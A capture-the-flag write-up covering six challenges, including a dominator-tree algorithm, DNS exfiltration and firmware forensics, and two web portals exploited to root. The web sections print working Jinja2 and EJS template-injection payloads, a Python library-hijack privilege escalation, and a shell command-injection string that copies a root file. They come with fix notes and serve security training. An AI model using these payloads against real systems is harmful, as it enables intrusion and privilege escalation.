<div align="center">

<img src="assets/banner.svg" alt="Operation Ruhr-of-Engagement: six challenges along a water pipe, 3200 points, animated" width="100%">

<br>

![Event](https://img.shields.io/badge/ECSC%20ALBANIA-2026-facc15?style=for-the-badge&labelColor=0b0f14)
![Score](https://img.shields.io/badge/SCORE-3200%20%2F%206%20CHALLENGES-22d3ee?style=for-the-badge&labelColor=0b0f14)
![Web](https://img.shields.io/badge/WEB-SSTI%20%E2%86%92%20ROOT%20%C3%97%202-ef4444?style=for-the-badge&labelColor=0b0f14)
![Forensics](https://img.shields.io/badge/DFIR-DNS%20EXFIL%20%C2%B7%20FIRMWARE-94a3b8?style=for-the-badge&labelColor=0b0f14)
![Code](https://img.shields.io/badge/CODING-LENGAUER--TARJAN-4ade80?style=for-the-badge&labelColor=0b0f14)

**Six challenges in one scenario, all solved: a graph algorithm, a hex boot log, a DNS leak, a firmware dump and two web portals taken to root.**

</div>

---

## 🏁 Scoreboard

| # | Challenge | Category | Points | Technique | Flag |
|:-:|---|---|---:|---|---|
| 1 | Pumpwerk-Engpass | Coding | 500 | Lengauer-Tarjan dominator tree | `ECSC_AL{9a1eeeaf03b04828993f5c83ae98b530}` |
| 2 | Zeche Prosper-Haniel UART Boot Log | Hardware | 200 | Hex bytes to ASCII | `ECSC_AL{d88cf314e7c948bcabfcc4d80e9ef2aa}` |
| 3 | Emscher DNS Exfiltration | Forensics | 400 | DNS exfiltration, base64, PDF | `ECSC_AL{6acdd7898b9244c5b0675c812dcf8536}` |
| 4 | RTU Firmware | ICS-SCADA | 450 | Flash dump, gzip streams, overlay | `ECSC_AL{90c85a1b4af74b73b324502e70bd20ab}` |
| 5 | Ruhr Flutschutz Portal | Web | 800 | Jinja2 SSTI, Python library hijack | `ECSC_AL{2b7b8937b8f941f784d3d2e04e4a0cf9}` |
| 6 | Lippe Schleuse | Web | 850 | EJS SSTI, command injection | `ECSC_AL{2f8ccb516b0c46b49e26bdc8284da0e5}` |
| | **Total** | | **3200** | | |

> [!NOTE]
> Read the [notes and limits](#-notes-and-limits) first if you want to know which parts were run again and which come from my solve notes. The original challenge files were not available when this document was made.

---

## 📑 Contents

1. [Pumpwerk-Engpass (Coding, 500)](#1--pumpwerk-engpass-coding-500-points)
2. [UART Boot Log (Hardware, 200)](#2--zeche-prosper-haniel-uart-boot-log-hardware-200-points)
3. [DNS Exfiltration (Forensics, 400)](#3--emscher-dns-exfiltration-forensics-400-points)
4. [RTU Firmware (ICS-SCADA, 450)](#4--rtu-firmware-ics-scada-450-points)
5. [Ruhr Flutschutz Portal (Web, 800)](#5--ruhr-flutschutz-portal-web-800-points)
6. [Lippe Schleuse (Web, 850)](#6--lippe-schleuse-web-850-points)
7. [Re-run the scripts](#7--re-run-the-scripts)
8. [Notes and limits](#-notes-and-limits)

---

## 1. 🧮 Pumpwerk-Engpass (Coding, 500 points)

**Flag:** `ECSC_AL{9a1eeeaf03b04828993f5c83ae98b530}`

### Task

Build the dominator tree of a directed graph and print the **sum of the subtree sizes of all vertices**. Limit: up to 50,000 vertices.

### Idea

A vertex `d` dominates `x` when every path from the root to `x` passes through `d`. The immediate dominators form a tree. In that tree, the size of the subtree of a vertex counts the vertex and everything it dominates, and the answer is the sum of those sizes.

<div align="center">
<img src="assets/dominator-tree.svg" alt="A five vertex flow graph, its dominator tree, and the sum of subtree sizes 5+3+2+1+1=12" width="100%">
</div>

### Solution

Lengauer-Tarjan, written **fully iteratively** (no recursion), because a recursive DFS or recursive path compression overflows the stack at 50,000 vertices.

1. Iterative DFS to number the vertices.
2. Iterative path compression (`compress`) for the `evaluate` function.
3. Semi-dominators in reverse DFS order, then the immediate dominators.
4. Subtree sizes in reverse DFS order. A vertex always has a larger DFS number than its immediate dominator, so one pass is enough.

The code was pasted directly into the editor of the challenge interface.

![The solution in the editor](images/01_editor_solution.png)

<details>
<summary><b>The full code</b> (<code>scripts/dominator.py</code>)</summary>

```python
"""Pumpwerk-Engpass: dominator tree (Lengauer-Tarjan, fully iterative) and the sum of all subtree sizes.
Input: first line "V E root", then E lines "u v" (directed edges, vertices 1..V)."""
import sys

def solve(n, edges, root):
    succ = [[] for _ in range(n + 1)]; pred = [[] for _ in range(n + 1)]
    for u, v in edges: succ[u].append(v); pred[v].append(u)
    # 1) iterative DFS numbering
    dfn = [0] * (n + 1); vertex = [0]; parent = [0] * (n + 1); cnt = 0
    stack = [(root, 0)]; dfn[root] = 1; vertex.append(root); cnt = 1
    while stack:
        u, i = stack.pop()
        if i < len(succ[u]):
            stack.append((u, i + 1)); v = succ[u][i]
            if not dfn[v]:
                cnt += 1; dfn[v] = cnt; vertex.append(v); parent[v] = u; stack.append((v, 0))
    semi = list(range(n + 1)); anc = [0] * (n + 1); label = list(range(n + 1))
    idom = [0] * (n + 1); bucket = [[] for _ in range(n + 1)]
    for v in range(1, n + 1): semi[v] = dfn[v]
    def compress(v):                       # iterative path compression
        path = []
        while anc[anc[v]]: path.append(v); v = anc[v]
        for w in reversed(path):
            a = anc[w]
            if semi[label[a]] < semi[label[w]]: label[w] = label[a]
            anc[w] = anc[a]
    def evaluate(v):
        if not anc[v]: return v
        compress(v); return label[v]
    for i in range(cnt, 1, -1):
        w = vertex[i]
        for v in pred[w]:
            if dfn[v]:
                u = evaluate(v)
                if semi[u] < semi[w]: semi[w] = semi[u]
        bucket[vertex[semi[w]]].append(w)
        p = parent[w]; anc[w] = p
        for v in bucket[p]:
            u = evaluate(v); idom[v] = u if semi[u] < semi[v] else p
        bucket[p] = []
    for i in range(2, cnt + 1):
        w = vertex[i]
        if idom[w] != vertex[semi[w]]: idom[w] = idom[idom[w]]
    # subtree sizes in reverse DFS order (children always have a larger dfs number than their idom)
    size = [0] * (n + 1)
    for i in range(cnt, 0, -1):
        w = vertex[i]; size[w] += 1
        if w != root: size[idom[w]] += size[w]
    return sum(size[vertex[i]] for i in range(1, cnt + 1)), idom, size

if __name__ == '__main__':
    data = sys.stdin.read().split(); n, m, r = int(data[0]), int(data[1]), int(data[2])
    e = [(int(data[3 + 2 * i]), int(data[4 + 2 * i])) for i in range(m)]
    print(solve(n, e, r)[0])
```

</details>

### Trusting the code

I compared it with a slow reference on 300 random graphs (vertex `d` dominates `x` when `x` becomes unreachable after `d` is removed) and timed it on the maximum size:

```bash
python3 -I test_dominator.py; python3 -I dominator.py < sample.txt
```

![300 random graphs, 0 mismatches, 50,000 vertices in 0.51 s](images/02_dominator_test.png)

I ran the same test again while writing this document, and I also checked three small graphs by hand against the drawing above:

| Input (`V E root`, then edges) | Dominator tree | Sum of subtree sizes |
|---|---|---:|
| `4 4 1`: 1>2, 1>3, 2>4, 3>4 | `1` is the immediate dominator of 2, 3 and 4 | `4+1+1+1` = **7** |
| `3 2 1`: 1>2, 2>3 | a chain 1, 2, 3 | `3+2+1` = **6** |
| `5 6 1`: 1>2, 2>3, 3>4, 4>2, 2>5, 1>5 | `1` over 2 and 5, `2` over 3, `3` over 4 | `5+3+2+1+1` = **12** |

The script printed 7, 6 and 12.

---

## 2. 🥾 Zeche Prosper-Haniel UART Boot Log (Hardware, 200 points)

**Flag:** `ECSC_AL{d88cf314e7c948bcabfcc4d80e9ef2aa}`

### Task

A UART serial boot log of an RTU controller. The flag was hidden in an error message.

### Solution

The boot log contains a line with "corrupted bytes" in hex. The first bytes `0x45 0x43 0x53 0x43 0x5F 0x41 0x4C 0x7B` are `ECSC_AL{`, so the whole line is the flag in ASCII. Converting every byte gives the flag.

```bash
grep 'Corrupted bytes' uart_boot.log; for b in $(grep -o '0x[0-9A-F][0-9A-F]' uart_boot.log); do printf "\x${b#0x}"; done; echo
```

![The hex bytes and the flag](images/03_uart_hex.png)

| Hex | ASCII |
|---|---|
| `45 43 53 43 5F 41 4C 7B` | `ECSC_AL{` |
| the 32 bytes between | the 32 hex characters of the flag |
| `7D` | `}` |

---

## 3. 📡 Emscher DNS Exfiltration (Forensics, 400 points)

**Flag:** `ECSC_AL{6acdd7898b9244c5b0675c812dcf8536}`

### Task

A pcap with suspicious DNS queries from a SCADA historian host.

### Solution

1. Parse the pcap by hand (no scapy), see `scripts/pc.py`.
2. Select the queries with this structure: `<seq>.<b64_chunk1>.<b64_chunk2>.exfil.ruhrscada-cdn.de`
3. Sort the **74 chunks** by the sequence number and join the two labels of each query.
4. Base64 decode (the URL-safe alphabet, `-` and `_` turned back into `+` and `/`, and the padding added). The result is a **PDF**.
5. Decompress the PDF streams with zlib and read the text (`... ) Tj` operators). The flag is in the text.

```bash
python3 -I exfil_extract.py exfil.pcap recovered.pdf; file recovered.pdf
```

![74 chunks, a PDF, and the flag in its text](images/04_dns_exfil.png)

The sequence runs `0..73`, the file starts with `%PDF-1.4`, and the text of the page is `SCADA historian export` followed by the flag.

> [!TIP]
> A domain name is limited to 63 characters per label, which is why the data is cut into two labels per query and numbered with a sequence number: DNS does not keep the order of the queries.

---

## 4. 🔧 RTU Firmware (ICS-SCADA, 450 points)

**Flag:** `ECSC_AL{90c85a1b4af74b73b324502e70bd20ab}`

### Task

An 8 MB flash dump of the controller RTU-07 and eight questions about the firmware.

### Solution

Structure: a 64 byte `RUHRFW` header followed by a SquashFS image (gzip compressed). Two gzip streams were decompressed:

- `0xa0`: the OS base configuration
- `0x85f`: the active **overlay** (the modified configuration)

The overlay overrides the base files, so the settings come from the overlay when both have the file.

<div align="center">
<img src="assets/flash-map.svg" alt="The flash dump: header, gzip stream of the OS base at 0xa0, gzip stream of the overlay at 0x85f; the overlay wins" width="100%">
</div>

```bash
python3 -I firmware_extract.py rtu07_flash.bin
```

![The two gzip streams and the settings](images/05_firmware.png)

The script finds every gzip stream by its magic bytes (`1f 8b 08`), unpacks it, and always takes a file from the stream with the highest offset, because that is the overlay.

### Answers (8 of 8)

| # | Question | Answer |
|:-:|---|---|
| 1 | OS | `RuhrOS 4.2.1` |
| 2 | Kernel | `5.15.167` |
| 3 | Shadow hash of root | `root:$6$Ruhrt4lsp3$mX8n...` (truncated in my notes, see the notes below) |
| 4 | PPPoE username | `rkag-rtu07` |
| 5 | WiFi SSID | `RUHR-RTU07-HMI` |
| 6 | WiFi password | `ruhr-talsperre-rtu07-secure` |
| 7 | Redirected ports | `3307,8443,9090` |
| 8 | C2 backdoor | `185.220.101.45:4444` (reverse shell in the crontab) |

---

## 5. 🌊 Ruhr Flutschutz Portal (Web, 800 points)

**Flag:** `ECSC_AL{2b7b8937b8f941f784d3d2e04e4a0cf9}`

### Task

A Flask web portal (RFMS v1.3.2). It needs remote code execution and then privilege escalation.

<div align="center">
<img src="assets/web-chains.svg" alt="Both web challenges as chains: template injection, low user, a root helper that trusts its input, root" width="100%">
</div>

### Step 1: Jinja2 template injection

The `station` field of `POST /report` is rendered as a template. The input `{{7*7}}` returned `49`.

### Step 2: remote code execution

```
station={{request.application.__globals__.__builtins__.__import__("os").popen("id").read()}}
```

```bash
for p in '{{7*7}}' '{{request.application.__globals__.__builtins__.__import__("os").popen("id").read()}}'; do curl -s -X POST "$TARGET/report" --data-urlencode "station=$p" | grep -o -E "^49$|uid=[a-z]+"; done
```

![49 and uid=portal](images/06_portal_ssti.png)

The answer shows that the code runs as the user `portal`.

### Step 3: privilege escalation

`sudo -l` shows:

```
(root) NOPASSWD: /usr/bin/python3 /opt/portal/diag.py
```

`diag.py` imports `portal_config` from `/opt/portal/`, and `portal_config.py` is **writable by the group `portal`**. The script runs as root, so whatever that module does, root does.

### Step 4: library hijacking

Write a malicious `portal_config.py`, then run the allowed command as root:

```python
import os
os.system("cat /root/root.txt > /tmp/flag")
```

```bash
sudo /usr/bin/python3 /opt/portal/diag.py
cat /tmp/flag
```

![The flag from /root/root.txt](images/07_portal_privesc.png)

> [!IMPORTANT]
> **Fix.** Do not render user input as a template, and never allow a root command to import code from a directory that a lower user can write to.

---

## 6. 🚪 Lippe Schleuse (Web, 850 points)

**Flag:** `ECSC_AL{2f8ccb516b0c46b49e26bdc8284da0e5}`

### Task

A Node.js web portal with the EJS template engine and a diagnostic relay that runs as root.

### Step 1: EJS template injection

In `POST /preview`:

```
template=<%- require('child_process').execSync('id').toString() %>
```

```bash
curl -s -X POST "$TARGET/preview" --data-urlencode "template=<%- require('child_process').execSync('id').toString() %>" | grep -o 'uid=[a-z-]*'
```

![uid=www-data](images/08_lippe_ssti.png)

The code runs as `www-data`.

### Step 2: the root relay

The process `schleusd.py` runs as root and listens on `127.0.0.1:7891`.

### Step 3: command injection

In `schleusd.py` the command `DIAG LOG` puts the message directly into a shell command:

```python
f"logger -t schleusd '{message}'"   # vulnerable
```

### Step 4: close the quote

Send a payload through a Python socket that closes the quote, copies the root flag and opens it for everyone:

```
DIAG LOG ' ; cp /root/root.txt /tmp/r && chmod 777 /tmp/r ; echo '
```

With that message, the shell receives:

```
logger -t schleusd '' ; cp /root/root.txt /tmp/r && chmod 777 /tmp/r ; echo ''
```

The first `''` is an empty argument for `logger`, `;` ends that command, and the two commands in the middle run as root. The last `''` closes the original quote.

```bash
python3 -c "import socket; s = socket.create_connection(('127.0.0.1', 7891)); s.sendall(b\"DIAG LOG ' ; cp /root/root.txt /tmp/r && chmod 777 /tmp/r ; echo '\n\"); s.close()"
cat /tmp/r
```

![The flag from /root/root.txt](images/09_lippe_root.png)

> [!IMPORTANT]
> **Fix.** Pass the message as an argument list (no shell), and do not run the relay as root.

---

## 7. 🔁 Re-run the scripts

The scripts need only Python 3 (standard library). `build_samples.py` makes the small sample files that the screenshots were taken from.

```bash
python3 build_samples.py samples
python3 test_dominator.py
python3 exfil_extract.py samples/exfil.pcap recovered.pdf
python3 firmware_extract.py samples/rtu07_flash.bin
```

I ran all of this while writing the document. The results:

```
random graphs checked: 300, mismatches: 0
V=50000 E=149999 sum of subtree sizes=107793 in 0.30 s

74 chunks, sequence 0..73
recovered.pdf: 4906 bytes, starts with b'%PDF-1.4'
text: SCADA historian export
text: ECSC_AL{6acdd7898b9244c5b0675c812dcf8536}

header: RUHRFW  size: 8388608
gzip stream at 0xa0: etc/os-release, etc/kernel-version, etc/shadow
gzip stream at 0x85f: etc/shadow, etc/ppp/chap-secrets, etc/config/wireless, etc/config/firewall, etc/crontabs/root
OS         : RuhrOS 4.2.1
Kernel     : 5.15.167
root hash  : $6$Ruhrt4lsp3$mX8n...
PPPoE user : rkag-rtu07
WiFi SSID  : RUHR-RTU07-HMI
WiFi pass  : ruhr-talsperre-rtu07-secure
Forwarded  : 3307,8443,9090
Crontab    : 185.220.101.45:4444 (reverse shell)
```

The sum `107793` is the same as in the screenshot. The time (0.30 s here, 0.51 s in the screenshot) depends on the machine, and the PDF size (4906 bytes here, 4732 in the screenshot) depends on the zlib build that compressed the sample.

---

## 📝 Notes and limits

- **The original challenge files and screenshots were not available** when this document was made, so the images are re-created:
  - Image 01 shows my own Lengauer-Tarjan code. It was checked against a slow reference (image 02), but it is a re-implementation of the idea and not necessarily the exact code that was submitted.
  - Images 02 to 05 are real runs of the scripts in `scripts/`, but on small sample files rebuilt by `build_samples.py` (a PDF split into 74 DNS chunks, an 8 MB flash image with gzip streams at `0xa0` and `0x85f`, and a UART log line). The values (flags, offsets, chunk count, settings) come from the notes. The original capture, flash dump and boot log were not used.
  - Images 06 to 09 show the commands and results written in the notes. They were not run against the challenge servers, and `$TARGET` stands for the challenge address.
  - Image 01 is an editor view and the Kali terminal look is a template.
- **What the re-run proves and what it does not.** The dominator code is checked by an independent slow reference. The other scripts show the method on samples that have the same structure, but the flags in those samples are put there from my notes, so the output is not independent proof of the flags. All six flags are as I recorded them during the event.
- **The shadow hash in the notes was cut after `mX8n`.** The full hash is needed for a complete answer to firmware question 3. The sample file uses filler after that point.
- The scripts split `__file__` at `/` to find their folder, which works on Linux. On Windows run them from the `scripts` folder without the `-I` flag.
- `make_shots.py`, the script that draws the images, is not included, because it only renders pictures and holds paths of my machine.
- All images are included unchanged.

**Scripts:** `dominator.py`, `test_dominator.py`, `build_samples.py`, `exfil_extract.py`, `firmware_extract.py`, `pc.py`, and `assets/make_assets.py` (the graphics) added here.

---

<div align="center">

<sub>exploitcartel ⚡ every pipe has a valve</sub>

</div>
